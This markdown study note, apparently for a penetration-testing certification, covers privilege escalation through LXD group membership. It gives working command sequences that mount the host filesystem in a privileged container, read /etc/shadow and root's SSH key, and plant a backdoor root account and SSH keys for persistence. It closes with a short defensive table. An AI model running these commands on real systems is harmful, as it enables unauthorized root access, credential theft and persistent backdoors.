```markdown
---
tags:
  - cpts
  - penetration-testing
  - "LXD Container Escape"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# 🐳 LXD Container Escape

> **🎯 Objective:** Exploit the LXD container manager for privilege escalation when a user is a member of the `lxd` group.

---

## 📋 Overview

LXD (Linux Daemon) can be exploited to escalate privileges if a user belongs to the `lxd` group. This involves creating privileged containers and mounting the host filesystem, leading to full root access on the host system.

**Key Concepts:**
- LXD Group Membership
- Privileged Containers
- Host Filesystem Mounting

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check if user is in lxd group
id | grep lxd
groups | grep lxd

# Example output:
# uid=1000(user) gid=1000(user) groups=1000(user),116(lxd)
```

### Service-Specific Enumeration
```bash
# List available LXC images
lxc image list 2>/dev/null

# Check existing containers
lxc list 2>/dev/null

# Check LXD service status
systemctl status lxd 2>/dev/null

# Check container templates in current directory
ls -la *.tar.* 2>/dev/null
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `*.tar.gz` / `*.tar.xz` | Container images |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| User in `lxd` group | Full system access via privileged containers | Critical |

### Misconfiguration Checklist
- [ ] User is a member of the `lxd` group.
- [ ] Privileged containers are allowed to mount host filesystems.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Existing Container Image
```bash
# List available images
lxc image list

# Create privileged container
lxc init image_name privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/bash

# Access host filesystem as root
cd /mnt/root/root
```

### Attack Vector 2: Import Custom Image
```bash
# If ubuntu-template.tar.xz or similar exists
lxc image import ubuntu-template.tar.xz --alias ubuntutemp

# Create privileged container
lxc init ubuntutemp privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/bash

# Root access to host filesystem
ls -la /mnt/root/
```

### Attack Vector 3: Build Alpine Image (if needed)
```bash
# Download Alpine image
wget https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine
chmod +x build-alpine
sudo ./build-alpine

# Import and use
lxc image import alpine*.tar.gz --alias alpine
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc  
lxc exec privesc /bin/sh
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Inside privileged container
cd /mnt/root

# Access host root directory
cd /mnt/root/root

# Read sensitive files
cat /mnt/root/etc/shadow
cat /mnt/root/root/.ssh/id_rsa

# Create backdoor user on host
echo 'backdoor:$6$salt$hash:0:0:root:/root:/bin/bash' >> /mnt/root/etc/passwd

# Add SSH key for persistence
mkdir -p /mnt/root/root/.ssh
echo "ssh-rsa AAAA..." >> /mnt/root/root/.ssh/authorized_keys
```

### Persistence & Lateral Movement
```bash
# Create backdoor user on host
useradd -m -s /bin/bash backdoor

# Add SSH key for persistence
mkdir -p /root/.ssh
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys
```

---

## 🗺️ Exam Mental Model

```text
LXD -> Group Membership (lxd) -> Privileged Containers -> Host Filesystem Mounting -> Root Access
```

> [!SUCCESS] LXD Rule of Thumb
> If a user is in the `lxd` group, they can create privileged containers and escalate to root.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| User in lxd group | Check group membership with `id` or `groups` | Remove users from lxd group |
| Privileged container creation | Monitor LXD service logs | Disable LXD if not needed |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Membership in the `lxd` group allows for privilege escalation via privileged containers.
> 2. Mounting the host filesystem from a container grants full root access on the host system.
> 3. Monitor and restrict LXD usage to prevent unauthorized escalations.

---

## 🔗 Related Topics

- [[LXC Privilege Escalation]]
- [[Container Security]]
- [[Linux Group Management]]

---

## 🧪 Practice

- [ ] HTB Room: `lxd-escape`
- [ ] CTF Challenge: `container-breakout`
- [ ] Reproduce exploit manually without tools
```